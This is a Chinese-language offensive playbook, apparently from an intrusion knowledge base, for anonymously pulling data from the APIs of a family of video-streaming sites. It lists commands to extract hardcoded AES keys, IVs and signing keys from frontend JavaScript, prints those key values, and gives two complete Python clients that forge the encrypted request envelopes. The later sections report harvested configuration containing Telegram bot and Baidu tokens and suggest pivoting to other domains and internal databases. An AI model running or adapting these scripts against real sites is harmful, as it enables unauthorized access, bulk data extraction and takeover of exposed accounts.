# maomi 影视站群 API 未认证数据面（前端硬编码 AES/签名密钥 → 离线复刻信封 → 匿名导出）

> 归类：unauthorized（接口无身份校验 + 前端密钥泄露）
> 适用：maomi 系影视/视频站群（openresty 前置 + 自研 `/api`，前端 SPA 加密信封）
> 两个变体：A = Vue `main.js` → `/api/config/base`（ms 时间戳、base64 常量）；B = React `assets/index-*.js` → `/api/config/lists`（秒时间戳、明文常量）
> 关联：本条是「公网直连」面；同族 SaaS 内网面另见 kb#700（`/demo/connect` 内网 API 代理）与 kb#708（ThinkPHP app_debug 泄露 DSN/密钥）

## 0. 一句话原理

网关对请求只做「信封校验」不做「身份校验」：
- 请求体固定为 `{"post-data": base64(AES-256-CBC(JSON(params+encode_sign))) }`；
- 网关要求 `suffix` 请求头命中固定值，且 `encode_sign` 校验通过，能解开信封就放行；
- 而 AES key、IV、MD5 签名密钥、suffix 全被硬编码在前端 JS。

⇒ 任何人拉一次前端 JS 就能离线构造合法信封，匿名读取生产 API 数据面。

## 1. 前置条件

- 目标 API 对外可达（`https://<HOST>/api`，openresty 前置）。
- 目标前端包可匿名下载：变体 A 为 `https://<静态域>/build1/static/js/main.<hash>.js`；变体 B 为独立静态域上的 `/assets/index-<hash>.js`（URL 从落地页 index.html 的 `<script src>` 取）。
- 无需账号 / Cookie / Authorization / CSRF。
- 本机若有系统代理，`curl` 加 `--noproxy '*'`、python 用 `trust_env=False`，否则可能落到 CDN 首页。
- 依赖 openssl CLI；也可用 pycryptodome 等价实现。

## 2. 从 main.js 提取常量（变体 A）

```bash
JS=$(curl -s "https://<静态域>/build1/static/js/main.<hash>.js")
echo "$JS" | grep -oE 'this\.(key|iv|sign_key|suffix)="[^"]+"'
```

本例命中（均为前端公开常量，不同部署会换）：

```
this.key="SWRUSnEwSGtscHVJNm11OGlCJU9PQCF2ZF40SyZ1WFc="   # base64，32B → AES-256 key
this.iv ="JDB2QGtySDdWMg=="                                # base64，10B → IV 前缀（其余 6B 由请求/响应后缀补齐）
this.sign_key="JkI2OG1AJXpnMzJfJXUqdkhVbEU0V2tTJjFKNiUleG1VQGZO"  # base64(36B) → MD5 加盐串
this.suffix=123456                                          # 请求头固定值（也是 IV 的 6B 后缀）
```

要点：
- `iv` 只给前 10 字节，**完整 IV(16B) = b64dec(iv) + 6 字节后缀**；请求用 `suffix` 常量，响应用响应里返回的 `suffix` 字段。
- `sign_key` 需 **base64 解码后当字符串**拼到 MD5 串尾。

## 3. 信封算法（变体 A，必须逐字对齐）

```
params = {system:2, timestamp:<当前毫秒>, device:"mobile", [业务参数如 site:1]}
signbase = 按 key 字典序拼接 "k=v&"... + b64dec(sign_key)
encode_sign = md5(signbase)                      # 加入 params
plain = JSON(params)
post-data = base64( AES-256-CBC( plain, key=b64dec(key), iv=b64dec(iv)+suffix ) )
body = {"post-data": post-data}
headers: Content-Type: application/json
         Accept: application/json, text/plain, */*
         suffix: 123456
         User-Agent: <iPhone Safari UA>
```

响应：`{"code":0,"msg":"操作成功","data":"<base64密文>","suffix":"xxxxxx"}`；
解密用 `iv=b64dec(iv)+ 响应suffix`，得到业务 JSON。

## 4. 可直接复用的客户端（变体 A）

```python
import base64, hashlib, json, subprocess, sys, time, urllib.request, urllib.error

KEY     = base64.b64decode("<this.key>")
IVB     = base64.b64decode("<this.iv>")
SIGNKEY = base64.b64decode("<this.sign_key>")
SUFFIX  = b"123456"
BASE    = "https://<HOST>/api"
UA      = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148"

def enc(pt, iv_suffix):
    iv = IVB + iv_suffix
    p = subprocess.run(["openssl","enc","-aes-256-cbc","-K",KEY.hex(),"-iv",iv.hex()],
                       input=pt, capture_output=True)
    if p.returncode: raise RuntimeError(p.stderr)
    return base64.b64encode(p.stdout).decode()

def dec(b64data, iv_suffix):
    s = b64data.replace("\\/","/").strip(); s += "=" * (-len(s) % 4)
    iv = IVB + iv_suffix
    p = subprocess.run(["openssl","enc","-d","-aes-256-cbc","-K",KEY.hex(),"-iv",iv.hex()],
                       input=base64.b64decode(s), capture_output=True)
    if p.returncode: raise RuntimeError("decrypt fail: " + p.stderr.decode()[:80])
    return p.stdout

def sign(params):
    s = ""
    for k in sorted(params):
        v = params[k]
        if isinstance(v, bool): v = "1" if v else ""
        s += f"{k}={v}&"
    s += SIGNKEY.decode()          # 注意：解码后的字符串直接追加
    return hashlib.md5(s.encode()).hexdigest()

def call(path, extra=None):
    params = {"system": 2, "timestamp": int(time.time()*1000), "device": "mobile"}
    if extra: params.update(extra)
    params["encode_sign"] = sign(params)
    plain = json.dumps(params, separators=(",",":"), ensure_ascii=False).encode()
    body  = json.dumps({"post-data": enc(plain, SUFFIX)}, separators=(",",":")).encode()
    req = urllib.request.Request(BASE + "/" + path, data=body, method="POST", headers={
        "Content-Type": "application/json",
        "Accept": "application/json, text/plain, */*",
        "suffix": "123456",
        "User-Agent": UA,
    })
    try:
        with urllib.request.urlopen(req, timeout=40) as r:
            code, raw = r.status, r.read()
    except urllib.error.HTTPError as e:
        code, raw = e.code, e.read()
    j = json.loads(raw)
    out = {"_http": code, "code": j.get("code"), "msg": j.get("msg"), "suffix": j.get("suffix")}
    if j.get("data"):
        out["data"] = dec(j["data"], j.get("suffix","").encode()[:6])
    return out

if __name__ == "__main__":
    path  = sys.argv[1] if len(sys.argv) > 1 else "config/base"
    extra = json.loads(sys.argv[2]) if len(sys.argv) > 2 else None
    r = call(path, extra)
    if isinstance(r.get("data"), bytes):
        r["data"] = r["data"][:2000].decode("utf-8","replace")
    print(json.dumps(r, ensure_ascii=False)[:3000])
```

用法：

```bash
python3 client.py config/base
python3 client.py list/base '{"site":1}'
python3 client.py index/home
python3 client.py topic/list
python3 client.py cili/list
python3 client.py user/info
```

## 5. 已验证的匿名接口（变体 A 实例）

| 接口 | 匿名结果 |
|---|---|
| `config/base` | 200 code=0，解密得 3918B 全站配置：`api_url`、`static_host`、`img_host`、`qr_host`（域名矩阵）、客服 token、telegram |
| `list/base` (`site=1`) | 200 code=0，`list.total=3077`、`per_page=50`，可翻页批量导出 |
| `index/home` | 200 code=0，约 171KB（九组视频列表） |
| `topic/list` | 200 code=0，约 589KB |
| `cili/list` | 200 code=0，约 81KB |
| `user/info` | 200 code=0（游客态信息） |

## 6. 判据（变体 A）

1. 无 Cookie / Authorization，仅凭 `suffix` 头 + 自造信封拿到 `HTTP 200` + `{"code":0,"msg":"操作成功"}` —— 说明身份从未参与判断；
2. 用 `iv=b64dec(iv前缀)+响应suffix` 能把 `data` 解成合法 UTF-8 JSON（配置项/`list.total` 等字段可读），说明加密协议复刻正确；
3. **阴性对照**：去掉 `suffix` 头 → `HTTP 406`（openresty 错误页）。200 与 406 的差异只由可复刻的头部+信封决定，不存在服务端秘密；
4. 响应 `suffix` 字段每次变化而仍能解密 → 后缀是会话级噪声，不是签名。

## 7. 失败时的常见原因（变体 A）

| 现象 | 原因 / 处理 |
|---|---|
| 一律 406 | 没带 `suffix` 头，或值不是前端常量；重新从 main.js 取 `this.suffix` |
| 200 但 `code` 非 0 / msg 报签名错 | `encode_sign` 算错：字段顺序（字典序）、`&` 结尾、`sign_key` 忘了 base64 解码、`timestamp` 单位用了秒 |
| 解密报 pad block corrupted | IV 拼错：前缀是 b64dec(10B)，后半截对请求是 suffix 常量、对响应是响应里的 `suffix` 字段 |
| `data` 里出现 `\/` | 先做 `\\/` → `/` 再 base64 解码 |
| 500 `{"message":"Server Error"}` 且无堆栈 | app_debug 已关（本例如此），无法从异常页取 APP_KEY/DSN，别在这条路上耗 |
| 返回站点首页/HTML | 本机系统代理劫持 → `--noproxy '*'` / `trust_env=False` |
| 静态域取不到 JS | 换落地页 index.html 里的 script src；前端 hash 会变，按正则匹配 `main.*.js` |

## 8. 边界 / 已证否

- 信封不是安全边界：密钥全在前端，任何访客可复刻；它只挡住「不会逆向的人」。
- `app_debug` 关闭，`page=abc&limit=x` 只回 500 `Server Error`，**取不到** APP_KEY / DSN / SQL —— 走这条拿数据库读写不成立。
- 本条是只读面。`user/*` 需要 token 的接口（如账单/私有资料）不带 token 返回空或游客态，不等于全开放。
- 分页导出注意只读、限速，不要把生产库扫崩。

## 9. 可接力方向

1. **配置里的域名矩阵** → 找同套系统的其它站点/静态域，横向确认是否同密钥同协议（同族常复用；变体 B 的永久域与防红轮换域即共用一套常量）。
2. **`user/info` / 客服 token** → 判断能否进一步触达运营侧接口（只读探测）。
3. 若同族存在 PHP 调试面，接 kb#700 的内网 `/demo/connect` 或 kb#708 的 app_debug 面拿内网 DB。

## 10. 脱敏说明

本条所有 AES key/IV/sign_key/suffix 均来自**目标前端公开 JS**（属于可公开复现的协议常量，非用户凭据），保留原文以便复用；目标主机名以 `<HOST>` / `<静态域>` 表示。真实配置中的客服 token、Telegram bot token、Telegram 群 ID、百度 JWT 与统计 ID 一律以 `<REDACTED>` 代指，不粘贴原值。

## 11. 变体 B：React SPA（`/assets/index-*.js`）+ `/api/config/lists`

同族另一套部署（永久运营域 + 防红轮换域共用同一套前端常量）走的是不同的路径与参数口径，**不能直接套变体 A 的 client.py**，差异如下：

| 维度 | 变体 A（Vue） | 变体 B（React） |
|---|---|---|
| 前端入口 | `/build1/static/js/main.<hash>.js` | `<独立静态域>/assets/index-<hash>.js` |
| 常量写法 | `this.key="..."` 等 | `key:"..."`、`iv:"..."`、`sign_key:"..."`、`suffix:"..."`、`baseURL:"/api"` |
| AES key | base64(32B)，需 b64dec | 32 字符明文 ASCII，直接当 32 字节 key |
| IV | b64dec(10B) + 6B 后缀 | 10 字符 ASCII 前缀 + 6 字符 suffix，**整串 ASCII 直接 hex 化** |
| sign_key | base64(36B)，解码后追加 | 32 字符明文，直接追加 |
| suffix 头 | `123456` | 短字母串（实测 `NWSdef`，同时是 IV 的 6B 后缀） |
| 默认参数 | `system:2, device:"mobile", timestamp:<毫秒>` | `site:2, device:2, timestamp:<秒>` |
| 签名串 | 字典序 `k=v&`... + b64dec(sign_key) | 字典序 `k=v&`... + sign_key（明文） |
| 解密后 code | `0` 表示成功 | `1` 表示成功 |
| 主配置接口 | `/api/config/base` | `/api/config/lists` |

### 11.1 取前端与抠常量

```bash
# 1) 落地页引用的静态域（本例静态域与业务域不同）
curl -sS --noproxy '*' https://<HOST>/ | grep -oE 'src="https://[^"]+index-[^"]+\.js"'
# 2) 直取 bundle 抠常量
curl -sS --noproxy '*' https://<静态域>/assets/index-<hash>.js \
  | grep -oE '(key|iv|sign_key|suffix|baseURL):"[^"]+"'
```

本例命中（前端公开常量，换部署会变）：

```
key:"0XxdjmI55ZjjqQLO3nI7gGqrBP0Vz9jS"      # 32 字符 ASCII → AES-256 key
iv:"RWf23muavY"                             # 10 字符前缀，+suffix(6) = 16B IV
sign_key:"NRkw0g3iJLDvw5tJ5PuVt5276z0SOuyL" # 明文，直接追加到 MD5 串尾
suffix:"NWSdef"                             # 请求头 suffix 值 / IV 后缀
baseURL:"/api"
```

### 11.2 信封算法（变体 B）

```
c = {"site":2, "device":2, "timestamp":<当前秒>, [业务参数]}
signbase = "".join(f"{k}={c[k]}&" for k in sorted(c)) + sign_key     # sign_key 明文
c["encode_sign"] = md5(signbase)
plain = JSON(c, separators=(",",":"))
body  = {"post-data": base64( AES-256-CBC(plain, key=key, iv=(iv_prefix+suffix)) )}
headers: suffix: <前端 suffix>   Content-Type: application/json   lang: zh
         User-Agent: <浏览器 UA>
```

响应：`HTTP 200 {"data":"<base64密文>","suffix":"xxxxxx"}` → 用 `iv=(iv_prefix+响应suffix)` 解密，
得 `{"code":1,"msg":"操作成功","data":{...}}`（注意成功码是 **1**，不是变体 A 的 0）。

### 11.3 可直接复用的脚本（变体 B）

```python
#!/usr/bin/env python3
import json,base64,hashlib,subprocess,time,sys,os
KEYHEX="305878646a6d4935355a6a6a71514c4f336e493767477172425030567a396a53"  # hex("0XxdjmI55ZjjqQLO3nI7gGqrBP0Vz9jS")
IV0="RWf23muavY"; SUF="NWSdef"; SIGNKEY="NRkw0g3iJLDvw5tJ5PuVt5276z0SOuyL"
def enc(js):
    iv=(IV0+SUF).encode().hex()
    p=subprocess.run(["openssl","enc","-aes-256-cbc","-K",KEYHEX,"-iv",iv],input=js.encode(),capture_output=True)
    return base64.b64encode(p.stdout).decode()
def dec(b64,suf):
    iv=(IV0+suf).encode().hex()
    p=subprocess.run(["openssl","enc","-d","-aes-256-cbc","-K",KEYHEX,"-iv",iv],input=base64.b64decode(b64),capture_output=True)
    return p.stdout.decode("utf-8","replace") if p.returncode==0 else "DECERR "+p.stderr.decode()
def sign(c):
    items="".join(f"{k}={c[k]}&" for k in sorted(c))
    return hashlib.md5((items+SIGNKEY).encode()).hexdigest()
def call(base,path,params=None,method="POST",tag=None,site=2):
    c={"site":site,"device":2,"timestamp":int(time.time())}
    c.update(dict(params or {}))
    c["encode_sign"]=sign(c)
    body=json.dumps({"post-data":enc(json.dumps(c,separators=(',',':')))})
    outp="api_"+(tag or path.strip('/').replace('/','_'))
    UA=os.environ.get("ARTEX_UA","Mozilla/5.0")
    cmd=["curl","-sS","-k","--compressed","-m","20","-A",UA,
         "-H","suffix: "+SUF,"-H","lang: zh","-H","Content-Type: application/json",
         "-X",method,"-d",body,"-o",outp+".body","-D",outp+".hdr",
         "-w","STAT %{http_code} %{size_download} %{content_type}"]
    url=base.rstrip('/')+'/'+path.lstrip('/')
    cmd.append(url)
    r=subprocess.run(cmd,capture_output=True,text=True)
    print("####",method,url,"->",r.stdout.strip(),r.stderr.strip()[:80])
    try:
        j=json.load(open(outp+".body"))
        if isinstance(j,dict) and "data" in j:
            print("PLAIN:",dec(j["data"],j.get("suffix",""))[:1500])
        else:
            print("RAW:",str(j)[:500])
    except Exception:
        print("BODY:",open(outp+".body",errors="replace").read()[:300])
if __name__=="__main__":
    call(sys.argv[1], sys.argv[2], json.loads(sys.argv[3]) if len(sys.argv)>3 else {})
```

用法：

```bash
python3 api.py https://<HOST> api/config/lists
python3 api.py https://<HOST> api/captcha/get
python3 api.py https://<HOST> api/user/credentials
```

### 11.4 变体 B 的实测回显与判据

- `POST /api/config/lists` → **200，4486B**，解密 `{"code":1,"msg":"操作成功","data":{...}}`。返回字段（值已脱敏）：
  - `static_host` / `ceshi_static_host` —— 生产静态域与测试静态域（大量业务 JS/图片从这里加载）
  - `life_domain` —— 永久运营域名（<REDACTED> 形态的轮换域体系入口）
  - `ai_bot_token` —— **Telegram bot token** `<REDACTED>`（拿到即可直接接管对应机器人，发消息/拉群成员）
  - `project_develop_group` —— Telegram 群/频道 ID `<REDACTED>`
  - `baidu_token_analysis` —— 百度商业平台 JWT `<REDACTED>`（可读投放/统计后台数据）
  - `baidu_hm_id` —— 百度统计站点 ID `<REDACTED>`
- 同签名面 `api/captcha/get` 匿名可取验证码；`api/user/credentials` 之类返回 **code 2000（需登录）** —— 说明该面是「逻辑未鉴权」，不是「校验缺失」，登录态接口仍是边界。
- **阴性对照（必做）**：同一 body 去掉 `encode_sign` → `200 {"code":1001,"msg":"签名错误"}`。说明服务端确实校验签名，本次成功来自前端密钥泄漏，而非服务端不校验。
- 同族防红/轮换域（另一域名）复测同 key 同协议同结果 —— 变体 B 的密钥在轮换域间共用，一个域被墙不影响利用。

### 11.5 变体 B 失败常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `code:1001 签名错误` | timestamp 用了毫秒（B 必须用秒）；sign_key 被误当 base64 解码；漏了每个 kv 结尾的 `&`；额外参数没参与签名而服务端有默认字段 |
| 解密乱码 / pad block corrupted | IV 拼法用了 b64dec；B 是 `(iv_prefix + suffix).encode()` 直接 hex |
| key 长度报错 | B 的 key 是 32 字符 ASCII，不要再 base64 解码 |
| 200 但 data 为空 | 接口本身是登录态（如 `user/credentials`，code 2000），换 `config/*`、`captcha/get` 这类公开面 |
| 落地页 200 但没有 index-*.js | 静态域可能独立/被防红；从 `<script src>` 或其域名列表取，或直接访问静态域根目录 |
